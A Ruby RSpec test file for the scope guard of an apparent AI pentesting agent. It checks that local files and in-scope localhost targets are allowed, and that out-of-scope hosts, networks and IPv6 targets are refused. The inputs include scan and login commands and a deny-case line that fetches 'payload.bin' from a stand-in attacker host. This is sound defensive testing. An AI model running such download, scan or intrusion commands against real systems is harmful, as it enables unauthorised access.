# frozen_string_literal: true

require 'spec_helper'
require 'json'

# Regression for mission 7fe343d5: once an engagement was open, 355 of 645
# tool calls were refused as "out_of_scope: swagger.json / 7d116810.bin /
# index.html / 127.0.0.0" — file names, artifact handles and a CIDR network
# address read as hosts — and every refusal was then counted as a tool
# failure the extinguish rule used against correct commands.
RSpec.describe PWN::Engagement, 'scope guard reads network targets only' do
  include_context 'pwn tmp sandbox'

  before do
    allow(Dir).to receive(:home).and_return(@tmp)
    stub_const('PWN::Engagement::ROOT', File.join(@tmp, 'engagements'))
    stub_const('PWN::Engagement::ACTIVE_FILE', File.join(@tmp, 'engagements', 'active'))
    described_class.open(name: 'securebank', scope_domains: %w[127.0.0.1 localhost], scope_cidrs: ['127.0.0.1/32'])
  end

  [
    { handle: '20261203_190821_7fe343d5/7d116810.bin', offset: 0, length: 2995 },
    { command: %q(grep -oE '"/api/[^"]*"' /tmp/securebank_pentest/recon/swagger.json | sort -u) },
    { command: 'curl -s http://127.0.0.1/index.html -o /tmp/securebank_pentest/recon/index.html' },
    { command: 'cd /tmp/securebank_pentest && head -c 600 A1_users_noauth.txt; cat results.json tr.json endpoints.txt' },
    { code: "require 'json'\nd = JSON.parse(File.read('/tmp/securebank_pentest/recon/swagger.json'))\nputs d['paths'].keys" },
    { command: 'cat site.js main.js login.html; ls -la sbtest.json; python3 parse.py; tar xzf recon.tar.gz' },
    { command: 'nmap -sV -p- 127.0.0.1/32; curl -s http://localhost:8080/api/Auth/Login' },
    { query: 'securebank swagger.json endpoints' },
    { command: 'for p in 1080 5000; do curl -sS -i --max-time 15 "http://127.0.0.1:$p/" | head -20; done' },
    { command: "python3 -c \"import sys\nfor line in sys.stdin:\n    print('###', name, '::', cmd.replace(chr(92)+'n', ' | '))\" < session_dump.txt" },
    { code: "ops.each do |o|\n  puts o\nend\nPWN::Plugins::TransparentBrowser.open(browser_type: :headless)\nself.class.name" },
    { command: 'curl -s http://127.0.0.1:5000/swagger/v1/swagger.json | python3 -m json.tool | head' },
    { command: %q(curl -s -d '{"userName":"alice@example.com","password":"x"}' -H 'Content-Type: application/json' http://127.0.0.1/api/Auth/Login) }
  ].each do |args|
    it "lets local files, artifact handles and in-scope targets through: #{args.values.first.to_s[0, 48]}" do
      expect(described_class.deny_if_out_of_scope(args: args)).to be_nil
    end
  end

  it 'still refuses real out-of-scope hosts, names and IPv6 targets in free text and typed fields' do
    expect(described_class.deny_if_out_of_scope(command: 'scan 8.8.8.8')).to include(code: 'SCOPE_DENY', violating: ['8.8.8.8'])
    expect(described_class.deny_if_out_of_scope(command: 'curl https://evil.example/payload.bin')).to include(violating: ['evil.example'])
    expect(described_class.deny_if_out_of_scope(command: 'nmap outside.example')).to include(violating: ['outside.example'])
    expect(described_class.deny_if_out_of_scope(command: 'nmap 10.0.0.0/8')).to include(violating: ['10.0.0.0/8'])
    expect(described_class.deny_if_out_of_scope(args: { host: 'first.example' })).to include(violating: ['first.example'])
    expect(described_class.deny_if_out_of_scope(args: { url: 'https://[2001:db8:2::42]:8443/path' })).to include(code: 'SCOPE_DENY')
    expect(described_class.deny_if_out_of_scope(args: { host: 'swagger.json' })).to include(violating: ['swagger.json'])
    expect(described_class.deny_if_out_of_scope(command: 'ssh root@jump.corp')).to include(violating: ['jump.corp'])
    expect(described_class.deny_if_out_of_scope(command: 'nikto -h intranet.acme.internal')).to include(violating: ['intranet.acme.internal'])
    expect(described_class.deny_if_out_of_scope(command: 'probe [2001:db8:2::42]:443')).to include(code: 'SCOPE_DENY')
    expect(described_class.deny_if_out_of_scope(command: "puts '::'")).to be_nil
  end

  it 'treats a CIDR inside the engagement range as in scope and its network address as the range' do
    described_class.open(name: 'lan', scope_cidrs: ['127.0.0.0/8'])
    expect(described_class.deny_if_out_of_scope(command: 'nmap -sn 127.0.0.0/8; nmap 127.0.0.0/24')).to be_nil
    expect(described_class.deny_if_out_of_scope(command: 'nmap 127.0.0.0/7')).to include(violating: ['127.0.0.0/7'])
  end

  describe 'through Dispatch' do
    let(:runtime_options) { { request: 'Analyze SecureBank', session_id: 'scope', request_id: 'scope', artifact_root: File.join(@tmp, 'requests'), trace: false, retrieve: false } }

    around do |example|
      previous = Thread.current[:pwn_request_runtime]
      example.run
    ensure
      Thread.current[:pwn_request_runtime] = previous
    end

    def dispatch(name, args)
      JSON.parse(PWN::AI::Agent::Dispatch.call(tool_call: { id: "#{name}-1", function: { name: name, arguments: JSON.generate(args) } }), symbolize_names: true)
    end

    it 'does not judge engagement_open against the previous engagement, so the mission can re-scope' do
      PWN::AI::Agent::Registry.discover
      Thread.current[:pwn_request_runtime] = PWN::AI::Agent::RequestRuntime.new(runtime_options)
      widened = dispatch('engagement_open', { name: 'securebank', scope_domains: %w[127.0.0.1 localhost securebank.local], scope_cidrs: ['127.0.0.0/8'] })
      expect(widened[:success]).to be(true), widened.inspect
      expect(described_class.status[:scope_cidrs]).to eq(['127.0.0.0/8'])
      expect(dispatch('engagement_status', {})[:success]).to be(true)
    end
  end

  describe 'harness decisions and the mistakes ledger' do
    it 'recognises scope/RoE refusals, checkpoints and incomplete finding contracts, and the loop keeps them out of the failure ledger' do
      mistakes = PWN::AI::Agent::Learning::Mistakes
      expect(mistakes.harness_decision?(raw: '{"success":false,"error":"out_of_scope: 8.8.8.8","code":"SCOPE_DENY","violating":["8.8.8.8"]}')).to be(true)
      expect(mistakes.harness_decision?(raw: '{"success":false,"error":"roe_deny: technique dos","code":"ROE_DENY"}')).to be(true)
      expect(mistakes.harness_decision?(raw: '{"success":false,"checkpoint":true,"payload_hash":"11335c848f4925d3","error":"checkpoint: identical finding_report payload"}')).to be(true)
      expect(mistakes.harness_decision?(raw: '{"success":false,"code":"FINDING_INCOMPLETE","draft_id":"abc","missing":["confidence"]}')).to be(true)
      expect(mistakes.harness_decision?(raw: '{"success":false,"error":"Errno::ENOENT"}')).to be(false)
      src = File.read(PWN::AI::Agent::Loop.method(:run).source_location.first)
      expect(src).to include("!Learning::Mistakes.harness_decision?(raw: raw)\n")
    end
  end
end
